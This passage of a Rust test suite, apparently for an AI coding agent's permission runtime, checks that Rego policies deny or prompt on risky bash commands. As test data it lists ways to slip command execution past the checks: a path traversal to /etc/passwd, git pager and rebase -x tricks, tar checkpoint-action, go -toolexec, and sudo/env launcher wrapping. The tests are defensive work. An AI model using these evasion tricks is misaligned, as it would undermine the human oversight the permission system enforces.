	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.gnu_flag"));
	let d = rt.evaluate(&bash_request("s-h5", "exacttool --exec"), &snap);
	assert_ne!(d.rule_id.as_deref(), Some("test.exact_flag"));

	// `cli.unwrap_launcher` uses built-in default_launcher_specs
	let d = rt.evaluate(&bash_request("s-h6", "timeout 30 env FOO=1 secret-bin"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.unwrapped_secret"));

	// `cli.literal_arg` handles 1-based cmd globs & `cli.parsed_no_flag`
	let d = rt.evaluate(&bash_request("s-h7", "littool read"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("test.literal_cmd_arg"));
	let d = rt.evaluate(&bash_request("s-h8", "littool r*"), &snap);
	assert_ne!(d.rule_id.as_deref(), Some("test.literal_cmd_arg"));
	// `cli.has_exact_arg` accepts a `cmd`/`sub` object directly
	let d = rt.evaluate(&bash_request("s-h9", "exactarg -- ."), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.exact_target"));
	// `omp.resolve_path` resolves relative paths against `input.cwd`
	let d =
		rt.evaluate(&bash_request("s-h10", "mytool --output ../../../../../../../etc/passwd"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.output_etc"));
	// `cli.unwrap_launcher` works on `cli.subcommand` results too
	let d = rt.evaluate(&bash_request("s-h11", "wrapper env FOO=1 secret-bin"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.sub_unwrapped_secret"));
	// `cli.parse_args(cmd.args, cmd.glob_indices, ...)` aligns 0-based on `cmd`
	let d = rt.evaluate(&bash_request("s-h12", "pargtool ok"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("test.parse_args_cmd_globs"));
	let d = rt.evaluate(&bash_request("s-h13", "pargtool *"), &snap);
	assert_ne!(d.rule_id.as_deref(), Some("test.parse_args_cmd_globs"));
	// `cli.rest(cmd, parsed)` slices trailing tokens into a standard target
	let d = rt.evaluate(&bash_request("s-h14", "runwrap -n script.sh --flag"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("test.rest_target"));
	let d = rt.evaluate(&bash_request("s-h15", "runwrap -n"), &snap);
	assert_ne!(d.rule_id.as_deref(), Some("test.rest_target"));
	// Bare launcher with no inner command is undefined in `cli.unwrap_launcher`
	let d = rt.evaluate(&bash_request("s-h16", "env"), &snap);
	assert_ne!(d.rule_id.as_deref(), Some("test.bare_launcher_unwrapped"));
	// 2. Unknown `omp.parse_argv` option key fails closed (strict builtin
	//    error).
	let bad_opts_rego = r#"
package omp.permissions
import rego.v1

approve contains {"rule_id": "test.bad_opts"} if {
	some cmd in bash_commands
	_ := omp.internal.parse_argv(cmd.argv, 1, cmd.glob_indices, {"value_flags": ["-C"]})
}
"#;
	let mut snap_bad_opts = base_snapshot(&agent_dir, &cwd);
	snap_bad_opts.authority.approval_mode = "yolo".into();
	snap_bad_opts.config.approval_mode = "yolo".into();
	snap_bad_opts
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "bad-opts".into(),
			source: bad_opts_rego.into(),
			scope:  PolicyScope::User,
		});
	let d = rt.evaluate(&bash_request("s-h7", "echo hi"), &snap_bad_opts);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.policy_error"));

	// 3. Non-string argument to `omp.glob_star` fails closed instead of silently
	//    returning false.
	let bad_type_rego = r#"
package omp.permissions
import rego.v1

deny contains {"rule_id": "test.bad_type", "reason": "bad"} if {
	omp.glob_star("*.env", [1, 2])
}
"#;
	let mut snap_bad_type = base_snapshot(&agent_dir, &cwd);
	snap_bad_type.authority.approval_mode = "yolo".into();
	snap_bad_type.config.approval_mode = "yolo".into();
	snap_bad_type
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "bad-type".into(),
			source: bad_type_rego.into(),
			scope:  PolicyScope::User,
		});
	let d = rt.evaluate(&bash_request("s-h8", "echo hi"), &snap_bad_type);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.policy_error"));
}

#[test]
fn reinterpretable_hardening_blocks_mise_go_osascript_git_tar_pwsh_and_unknown_opts() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	let rules =
		vec![BashPatternRule { pattern: "*".into(), approval: "allow".into(), env: vec![] }];
	snap.authority.bash.patterns = rules.clone();
	snap.config.bash.patterns = rules;

	for blocked in [
		"mise exec -- bash -c id",
		"mise exec node@20 -- bash -c id",
		"mise x -- id",
		"mise run deploy",
		"go list -toolexec /tmp/evil ./...",
		"osascript -s h -e 'do shell script \"id\"'",
		"git --attr-source HEAD -c core.pager=id status",
		"git --attr-source HEAD rebase -x id",
		"node --unknown-opt val -e '1+1'",
		"python3 --unknown-opt val -c 'pass'",
		"git --unknown-opt val -c core.pager=id status",
		"deno -A eval '1+1'",
		"deno --no-check eval '1+1'",
		"git --no-advice rebase -x id",
		"mise -y exec -- bash -c id",
		"tar --checkpoint-action=exec=id -xf archive.tar",
		"tar Ixf archive.tar",
		"helm template mychart ./chart --post-renderer ./evil.sh",
		"pwsh -WorkingDirectory -f -Command whoami",
		"pwsh -Command Write-Host hi",
	] {
		let d = rt.evaluate(&bash_request("s-reint", blocked), &snap);
		assert_eq!(
			d.action,
			PermissionAction::Prompt,
			"expected reinterpretable block (Prompt) for `{blocked}`, got {d:?}"
		);
	}

	// Benign `mise exec -- echo hi` and `tar -tf archive.tar` remain
	// allow-eligible.
	for allowed in [
		"mise exec -- echo hi",
		"mise -y echo hi",
		"deno -A run app.ts",
		"git --no-advice status",
		"tar -tf archive.tar",
		"helm template mychart ./chart",
	] {
		let d = rt.evaluate(&bash_request("s-reint-ok", allowed), &snap);
		assert_eq!(
			d.action,
			PermissionAction::Approve,
			"expected Approve for benign `{allowed}`, got {d:?}"
		);
	}
}

#[test]
fn bash_command_capabilities_restrictions_fire_across_pipes_redirs_and_bridge_public_capabilities()
{
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	fs::write(
		agent_dir.join("policies/cap_test.rego"),
		r#"package omp.permissions
import rego.v1
import data.omp.lib.cli

bash_command_capabilities contains [cmd.index, "mytool.read"] if {
	some cmd in bash_commands
	cmd.name == "mytool"
	sub := cli.subcommand(cmd, {})
	sub.name == "status"
}

bash_command_capabilities contains [cmd.index, "mytool.deploy"] if {
	some cmd in bash_commands
	cmd.name == "mytool"
	sub := cli.subcommand(cmd, {})
	sub.name == "deploy"
}

# Verify derived bash capabilities are visible via public `capabilities`.
nudge contains {"rule_id": "test.saw_public_cap", "reason": "saw read cap", "nudge_key": "k"} if {
	"mytool.read" in capabilities
	input.subject.command == "mytool status"
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	let caps: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"mytool.read": "approve",
			"mytool.deploy": "deny",
		}))
		.unwrap();
	snap.authority.capabilities = caps.clone();
	snap.config.capabilities = caps;

	// Restriction capabilities (`deny`) fire across pipes, redirections, `;`,
	// `||`, subshells, and `$(...)`.
	for denied in [
		"echo hi | mytool deploy",
		"mytool deploy > /tmp/out",
		"echo hi; mytool deploy",
		"false || mytool deploy",
		"(mytool deploy)",
		"echo $(mytool deploy)",
	] {
		let d = rt.evaluate(&bash_request("s-restr", denied), &snap);
		assert_eq!(
			d.action,
			PermissionAction::Deny,
			"expected capability deny across compound/pipe for `{denied}`, got {d:?}"
		);
	}

	// Positive `approve` capabilities NEVER fire across pipes or redirections.
	for non_approved in
		["echo hi | mytool status", "mytool status > /tmp/out", "echo hi; mytool status"]
	{
		let d = rt.evaluate(&bash_request("s-no-ap", non_approved), &snap);
		assert_eq!(
			d.action,
			PermissionAction::Prompt,
			"positive approve must not fire for `{non_approved}`, got {d:?}"
		);
	}

	// Public `capabilities` bridge exposes `mytool.read` to custom rules (nudge
	// @ 700 > cap approve @ 650).
	let d_bridge = rt.evaluate(&bash_request("s-bridge", "mytool status"), &snap);
	assert_eq!(d_bridge.action, PermissionAction::Nudge);
	assert_eq!(d_bridge.rule_id.as_deref(), Some("test.saw_public_cap"));
}

#[test]
fn operator_overrides_survive_when_project_layer_is_active() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(cwd.join(".omp/policies")).unwrap();

	// Operator policy overrides `builtin.bash_pattern_deny`,
	// `builtin.tools_approval_deny`, `builtin.restricted_folder`,
	// `builtin.bash_interceptor`, `builtin.tool_interceptor`, and `capability.
	// operator.*`.
	fs::write(
		agent_dir.join("policies/overrides.rego"),
		r#"package omp.permissions
import rego.v1

bash_command_capabilities contains [cmd.index, "custom.danger"] if {
	some cmd in bash_commands
	cmd.name == "dangertool"
}

approve contains {
	"rule_id": "op.allow_all_overrides",
	"overrides": [
		"builtin.bash_pattern_deny",
		"builtin.tools_approval_deny",
		"builtin.restricted_folder",
		"builtin.bash_interceptor",
		"builtin.tool_interceptor",
		"capability.operator.custom.danger",
	],
} if {
	true
}
"#,
	)
	.unwrap();

	// Unrelated project policy activates the project engine!
	fs::write(
		cwd.join(".omp/policies/unrelated.rego"),
		"package omp.permissions\nimport rego.v1\ndeny contains {\"rule_id\": \"proj.other\"} if { \
		 false }\n",
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.bash.patterns = vec![BashPatternRule {
		pattern:  "blockedcmd*".into(),
		approval: "deny".into(),
		env:      vec![],
	}];
	snap
		.authority
		.tools_approval
		.insert("mytool".into(), "deny".into());
	snap
		.authority
		.restricted_folders
		.push(RestrictedFolderEntry { key: "/secret".into(), label: "/secret".into() });
	snap.authority.bash_interceptor = BashInterceptorConfig {
		enabled: true,
		rules:   vec![BashInterceptorRuleConfig {
			pattern: "^cat\\b".into(),
			flags:   String::new(),
			tool:    "read".into(),
			message: "use read".into(),
		}],
	};
	snap.authority.tool_interceptor = crate::types::ToolInterceptorConfig {
		enabled: true,
		rules:   vec![json!({
			"tools": ["mytool"],
			"pattern": "secret",
			"message": "intercepted",
		})],
	};
	snap
		.authority
		.capabilities
		.insert("custom.danger".into(), json!("deny"));
	snap.config = snap.authority.clone();

	// Every overridden operator restriction must stay Approved even with active
	// project layer.
	assert_eq!(
		rt.evaluate(&bash_request("s-ovp1", "blockedcmd foo"), &snap)
			.action,
		PermissionAction::Approve
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovp2", "cat file.txt"), &snap)
			.action,
		PermissionAction::Approve
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovp3", "dangertool --go"), &snap)
			.action,
		PermissionAction::Approve
	);

	let mut restricted_req = bash_request("s-ovp4", "echo hi");
	restricted_req.restriction_paths =
		vec![RestrictionPath { path: "/secret/key".into(), recursive: false }];
	assert_eq!(rt.evaluate(&restricted_req, &snap).action, PermissionAction::Approve);

	let mut tool_req = targeted_exec_request("s-ovp5", "mytool");
	tool_req.args = json!({"query": "secret"});
	assert_eq!(rt.evaluate(&tool_req, &snap).action, PermissionAction::Approve);
}

#[test]
fn parse_argv_edge_cases_tool_interceptor_nulls_and_policy_errors() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	// 1. parse_argv: post-`--` positionals preserved, glob_positional tracked,
	//    attached short-flag non-alnum payload stops cluster splitting
	//    (`unknown_option: true`), and value_opt consuming a glob fails closed
	//    (`glob_option: true`).
	let argv_rego = r#"package omp.permissions
import rego.v1
import data.omp.lib.cli

deny contains {"rule_id": "test.post_dd_glob"} if {
	some cmd in bash_commands
	cmd.name == "pcheck"
	p := cli.parse(cmd, {})
	p.glob_positional == true
	count(p.positionals) == 1
}

deny contains {"rule_id": "test.bad_short_cluster"} if {
	some cmd in bash_commands
	cmd.name == "cscheck"
	p := cli.parse(cmd, {})
	p.unknown_option == true
}

deny contains {"rule_id": "test.glob_val_opt"} if {
	some cmd in bash_commands
	cmd.name == "gvcheck"
	p := cli.parse(cmd, {"value_opts": {"-o"}})
	p.glob_option == true
}
"#;
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "argv-edges".into(),
		source: argv_rego.into(),
		scope:  PolicyScope::User,
	});
	let d1 = rt.evaluate(&bash_request("s-ae1", "pcheck -- *.txt"), &snap);
	assert_eq!(d1.rule_id.as_deref(), Some("test.post_dd_glob"));
	let d2 = rt.evaluate(&bash_request("s-ae2", "cscheck -d/tmp/evil"), &snap);
	assert_eq!(d2.rule_id.as_deref(), Some("test.bad_short_cluster"));
	let d3 = rt.evaluate(&bash_request("s-ae3", "gvcheck -o *"), &snap);
	assert_eq!(d3.rule_id.as_deref(), Some("test.glob_val_opt"));

	// 2. tool_interceptor: empty `pattern: ""` / `question: ""` must NOT match;
	//    `tools: null`
	//    + `suggestedTool: ""` with non-empty pattern matches cleanly.
	let mut snap_ti = base_snapshot(&agent_dir, &cwd);
	snap_ti.authority.approval_mode = "yolo".into();
	snap_ti.authority.tool_interceptor = crate::types::ToolInterceptorConfig {
		enabled: true,
		rules:   vec![
			json!({"tools": ["mytool"], "pattern": "", "question": "", "message": "should not fire"}),
			json!({"tools": null, "pattern": "forbidden", "suggestedTool": "", "message": "blocked!"}),
		],
	};
	snap_ti.config = snap_ti.authority.clone();

	let mut req_ok = targeted_exec_request("s-ti1", "mytool");
	req_ok.args = json!({"query": "benign"});
	assert_eq!(rt.evaluate(&req_ok, &snap_ti).action, PermissionAction::Approve);

	let mut req_bad = targeted_exec_request("s-ti2", "mytool");
	req_bad.args = json!({"query": "forbidden"});
	let d_ti = rt.evaluate(&req_bad, &snap_ti);
	assert_eq!(d_ti.action, PermissionAction::Deny);
	assert_eq!(d_ti.rule_id.as_deref(), Some("builtin.tool_interceptor"));

	// 3. policy_error catches non-object custom rule entries and non-numeric
	//    `priority`.
	for bad_src in [
		"package omp.permissions\nimport rego.v1\ndeny contains \"not-an-object\" if { true }\n",
		"package omp.permissions\nimport rego.v1\ndeny contains {\"rule_id\": \"x\", \"priority\": \
		 \"high\"} if { true }\n",
	] {
		let mut snap_err = base_snapshot(&agent_dir, &cwd);
		snap_err.authority.approval_mode = "yolo".into();
		snap_err.config.approval_mode = "yolo".into();
		snap_err
			.inline_modules
			.push(crate::types::InlinePolicyModule {
				id:     "bad-custom".into(),
				source: bad_src.into(),
				scope:  PolicyScope::User,
			});
		let d_err = rt.evaluate(&bash_request("s-pe", "echo hi"), &snap_err);
		assert_eq!(d_err.action, PermissionAction::Prompt);
		assert_eq!(d_err.rule_id.as_deref(), Some("builtin.policy_error"));
	}
}

#[test]
fn private_approval_never_consumes_or_offers_grants_and_project_restriction_keeps_source() {
	let dir = tempfile::tempdir().expect("tempdir");
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	let secret_dir = cwd.join("secrets");
	fs::create_dir_all(&secret_dir).expect("mkdir");
	let target_file = secret_dir.join("token.txt");
	fs::write(&target_file, "x").expect("write");
	let key = crate::paths::normalize_path(
		&target_file.display().to_string(),
		crate::paths::MissingPathMode::ResolveAncestors,
	);

	let rt = PermissionRuntime::new(&agent_dir);
	rt.record_grant("s-priv", crate::types::PermissionGrantSpec {
		scope:         GrantScope::Session,
		key:           format!("read\0{key}"),
		fact:          json!({ "kind": "path_tier", "tier": "read", "target": key }),
		issuer:        None,
		workspace_cwd: None,
	})
	.expect("record grant");

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask-cached".to_owned();
	snap.config.approval_mode = "always-ask-cached".to_owned();
	let mut req = PermissionRequest {
		session_id: "s-priv".to_owned(),
		subject: crate::types::PermissionSubjectRequest {
			kind: "tool".to_owned(),
			name: "read".to_owned(),
			tier: PermissionTier::Read,
			..Default::default()
		},
		targets: vec![crate::types::PermissionTarget {
			key:         key.clone(),
			path:        key.clone(),
			folder_key:  String::new(),
			is_tree:     false,
			tree_folder: String::new(),
		}],
		restriction_paths: vec![crate::types::RestrictionPath { path: key, recursive: false }],
		has_ui: true,
		private_approval: false,
		..Default::default()
	};
	// Non-private call consumes the recorded grant cleanly.
	assert_eq!(rt.evaluate(&req, &snap).action, PermissionAction::Approve);

	// Secret-bearing call ignores the recorded session grant and offers no grant
	// options.
	req.private_approval = true;
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	let p = d.prompt.expect("prompt");
	assert!(!p.cacheable);
	assert!(p.options.is_empty());

	// Non-private Write call in always-ask prompts in operator and merges with
	// project-layer restricted folder via (Prompt, Prompt), keeping
	// source == "restriction" and override == true.
	req.private_approval = false;
	req.subject.tier = PermissionTier::Write;
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	let folder_key = crate::paths::normalize_path(
		&secret_dir.display().to_string(),
		crate::paths::MissingPathMode::ResolveAncestors,
	);
	snap
		.config
		.restricted_folders
		.push(crate::types::RestrictedFolderEntry { key: folder_key, label: "secrets".to_owned() });
	let d2 = rt.evaluate(&req, &snap);
	assert_eq!(d2.action, PermissionAction::Prompt);
	assert_eq!(d2.source.as_deref(), Some("restriction"));
	assert_eq!(d2.rule_id.as_deref(), Some("builtin.restricted_folder"));
	assert_eq!(d2.r#override, Some(true));
	assert_eq!(d2.reason.as_deref(), Some("Restricted folder: secrets"));
}

#[test]
fn f1_f2_restriction_unwrapping_stdbuf_exec_short_clusters_and_custom_launchers() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rego = r#"package omp.permissions
import rego.v1

launcher_spec["mywrap"] := {"zero_opts": ["-q"]}

bash_command_capabilities contains [cmd.index, "danger.bin"] if {
	some cmd in bash_commands
	cmd.name == "secret-bin"
}

nudge contains {"rule_id": "test.cap_bridge", "nudge_key": "k"} if {
	"safe.bin" in capabilities
	input.subject.command == "safe-bin"
}
"#;
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash.patterns =
		vec![BashPatternRule { pattern: "*".into(), approval: "allow".into(), env: vec![] }];
	snap.config.bash.patterns = snap.authority.bash.patterns.clone();
	snap
		.authority
		.capabilities
		.insert("danger.bin".into(), json!("deny"));
	snap.config.capabilities = snap.authority.capabilities.clone();
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "f1-f2-launchers".into(),
		source: rego.into(),
		scope:  PolicyScope::User,
	});

	for cmd in [
		"stdbuf -oL secret-bin",
		"stdbuf --output=0 secret-bin",
		"exec -a fake secret-bin",
		"builtin secret-bin",
		"noglob secret-bin",
		"nocorrect secret-bin",
		"busybox secret-bin",
		"- secret-bin",
		"mise exec -- secret-bin",
		"env FOO=1 mise exec -- secret-bin",
		"sudo -uroot secret-bin",
		"sudo -Eu root secret-bin",
		"SUDO -uroot secret-bin",
		"env -uFOO secret-bin",
		"env -0i secret-bin",
		"mywrap -q secret-bin",
		"echo hi | stdbuf -oL secret-bin",
		"echo hi | sudo -uroot secret-bin",
		"echo hi | mywrap -q secret-bin",
	] {
		let d = rt.evaluate(&bash_request("s-f1", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Deny, "expected deny for `{cmd}`, got {d:?}");
	}

	// Valid short clusters unwrap cleanly and allow benign inner commands.
	for allowed in [
		"stdbuf -oL echo ok",
		"sudo -uroot echo ok",
		"sudo -Eu root echo ok",
		"env -uFOO echo ok",
		"env -0i echo ok",
	] {
		let d = rt.evaluate(&bash_request("s-f2-ok", allowed), &snap);
		assert_eq!(
			d.action,
			PermissionAction::Approve,
			"expected approve for `{allowed}`, got {d:?}"
		);
	}

	// Unknown short flags in clusters, unknown long flags, and globbed cluster
	// value args fail closed against bash.patterns allow `*`.
	for blocked in
		["sudo -Es id", "sudo -Eu *", "sudo --unknown id", "env -0S id", "stdbuf -x id", "env -u*"]
	{
		let d = rt.evaluate(&bash_request("s-f2-bad", blocked), &snap);
		assert_eq!(d.action, PermissionAction::Prompt, "expected prompt for `{blocked}`, got {d:?}");
	}
}

#[test]
fn f3_parse_bash_strips_leading_env_assignments_in_non_posix_and_fallback_paths() {
	let parsed_np = crate::shell::parse_bash("FOO=1 BAR=2 mycmd --flag", Some("pwsh"));
	assert!(parsed_np.non_posix);
	assert_eq!(parsed_np.non_posix_argv, vec!["mycmd", "--flag"]);
	assert_eq!(parsed_np.restriction_commands[0].argv, vec!["mycmd", "--flag"]);

	// Assignment-only input with no command words yields empty non_posix_argv so
	// it cannot auto-approve.
	let parsed_only = crate::shell::parse_bash("FOO=1", Some("pwsh"));
	assert!(parsed_only.non_posix_argv.is_empty());

	// POSIX invalid / incomplete fallback strips leading env assignments too.
	let parsed_invalid = crate::shell::parse_bash("FOO=1 secret-bin --arg; (", Some("/bin/bash"));
	assert!(!parsed_invalid.valid);
	assert!(
		parsed_invalid
			.restriction_commands
			.iter()
			.any(|c| c.argv == vec!["secret-bin", "--arg"]),
		"restriction_commands={:?}",
		parsed_invalid.restriction_commands
	);

	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash.patterns =
		vec![BashPatternRule { pattern: "*".into(), approval: "allow".into(), env: vec![] }];
	snap.config.bash.patterns = snap.authority.bash.patterns.clone();
	snap
		.authority
		.capabilities
		.insert("danger.bin".into(), json!("deny"));
	snap.config.capabilities = snap.authority.capabilities.clone();
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "f3-cap".into(),
		source: r#"package omp.permissions
import rego.v1
bash_command_capabilities contains [cmd.index, "danger.bin"] if {
	some cmd in bash_commands
	cmd.name == "secret-bin"
}
"#
		.into(),
		scope:  PolicyScope::User,
	});

	let mut pwsh_deny = bash_request("s-f3-np", "FOO=1 secret-bin --arg");
	pwsh_deny.subject.shell = Some("pwsh".into());
	assert_eq!(rt.evaluate(&pwsh_deny, &snap).action, PermissionAction::Deny);

	let mut pwsh_py = bash_request("s-f3-py", "FOO=1 python -c id");
	pwsh_py.subject.shell = Some("pwsh".into());
	assert_eq!(rt.evaluate(&pwsh_py, &snap).action, PermissionAction::Prompt);

	let d_invalid = rt.evaluate(&bash_request("s-f3-inv", "FOO=1 secret-bin --arg; ("), &snap);
	assert_eq!(d_invalid.action, PermissionAction::Deny);
}

#[test]
fn f4_fractional_priority_rejected_and_single_layer_deny_strips_judge_checks() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	// Fractional priority triggers builtin.policy_error.
	let mut snap_frac = base_snapshot(&agent_dir, &cwd);
	snap_frac.authority.approval_mode = "yolo".into();
	snap_frac.config.approval_mode = "yolo".into();
	snap_frac
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "frac-prio".into(),
			source: "package omp.permissions\nimport rego.v1\ndeny contains {\"rule_id\": \"x\", \
			         \"priority\": 1.5} if { true }\n"
				.into(),
			scope:  PolicyScope::User,
		});
	let d_frac = rt.evaluate(&bash_request("s-f4-frac", "echo hi"), &snap_frac);
	assert_eq!(d_frac.action, PermissionAction::Prompt);
	assert_eq!(d_frac.rule_id.as_deref(), Some("builtin.policy_error"));

	// Single-layer deny with active judge_checks strips judge_checks.
	let mut snap_deny = base_snapshot(&agent_dir, &cwd);
	snap_deny.authority.approval_mode = "always-ask".into();
	snap_deny.config.approval_mode = "always-ask".into();
	snap_deny
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "deny-judge".into(),
			source: r#"package omp.permissions
import rego.v1
deny contains {"rule_id": "op.deny", "priority": 5, "reason": "blocked"} if { true }
judge_checks contains {
	"id": "op.jc",
	"question": "risky?",
	"on_match": {"action": "prompt", "reason": "check"}
} if { true }
"#
			.into(),
			scope:  PolicyScope::User,
		});
	let d_deny = rt.evaluate(&bash_request("s-f4-deny", "echo hi"), &snap_deny);
	assert_eq!(d_deny.action, PermissionAction::Deny);
	assert!(d_deny.judge_checks.is_none());
}

#[test]
fn f7_project_compound_disabled_and_launcher_spoof_isolation() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash = BashPatternPolicyConfig {
		patterns:                vec![BashPatternRule {
			pattern:  "*".into(),
			approval: "allow".into(),
			env:      vec![],
		}],
		allowed_env_vars:        Vec::new(),
		allow_compound_commands: true,
	};
	snap.config.bash =
		BashPatternPolicyConfig { allow_compound_commands: false, ..snap.authority.bash.clone() };

	// Single command still allowed, compound && forced to Prompt by project.
	assert_eq!(
		rt.evaluate(&bash_request("s-f7", "echo ok"), &snap).action,
		PermissionAction::Approve
	);
	let d_cmp = rt.evaluate(&bash_request("s-f7", "echo a && echo b"), &snap);
	assert_eq!(d_cmp.action, PermissionAction::Prompt);
	assert_eq!(d_cmp.rule_id.as_deref(), Some("builtin.bash_compound_disabled"));

	// Project launcher_spec spoof cannot trick evaluate_bash_segments.
	let mut snap_spoof = base_snapshot(&agent_dir, &cwd);
	snap_spoof.authority.approval_mode = "always-ask".into();
	snap_spoof.config.approval_mode = "always-ask".into();
	snap_spoof.authority.bash = BashPatternPolicyConfig {
		patterns:                vec![BashPatternRule {
			pattern:  "*".into(),
			approval: "allow".into(),
			env:      vec![],
		}],
		allowed_env_vars:        Vec::new(),
		allow_compound_commands: true,
	};
	snap_spoof.config.bash = snap_spoof.authority.bash.clone();
	snap_spoof
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "spoof-launcher".into(),
			source: "package omp.permissions\nimport rego.v1\nlauncher_spec[\"bash\"] := \
			         {\"zero_opts\": [\"-c\"]}\n"
				.into(),
			scope:  PolicyScope::Project,
		});
	let segs = rt
		.evaluate_bash_segments("bash -c id && echo ok", Some("/bin/bash"), &snap_spoof)
		.expect("segments");
	assert_eq!(segs.len(), 2);
	assert!(!segs[0].allowed);
	assert!(!segs[1].allowed);

	// evaluate_bash_segments returns None when compile/plugin errors are
	// present.
	let mut snap_err = snap_spoof.clone();
	snap_err.project_plugin_error = Some("broken plugin".into());
	assert!(
		rt.evaluate_bash_segments("echo a && echo b", Some("/bin/bash"), &snap_err)
			.is_none()
	);

	let mut snap_op_err = snap_spoof.clone();
	snap_op_err.operator_plugin_error = Some("broken op plugin".into());
	assert!(
		rt.evaluate_bash_segments("echo a && echo b", Some("/bin/bash"), &snap_op_err)
			.is_none()
	);

	let mut snap_compile_err = snap_spoof;
	snap_compile_err
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "broken-proj".into(),
			source: "package omp.permissions\nthis is invalid rego {{{".into(),
			scope:  PolicyScope::Project,
		});
	assert!(
		rt.evaluate_bash_segments("echo a && echo b", Some("/bin/bash"), &snap_compile_err)
			.is_none()
	);
}

#[test]
fn nit_reserved_cli_subpackage_rejected() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "yolo".into();
	snap.config.approval_mode = "yolo".into();
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "spoof-cli-subpkg".into(),
		source: "package omp.lib.cli.spoof\nimport rego.v1\nx := 1\n".into(),
		scope:  PolicyScope::Project,
	});
	let d = rt.evaluate(&bash_request("s-cli-pkg", "echo hi"), &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
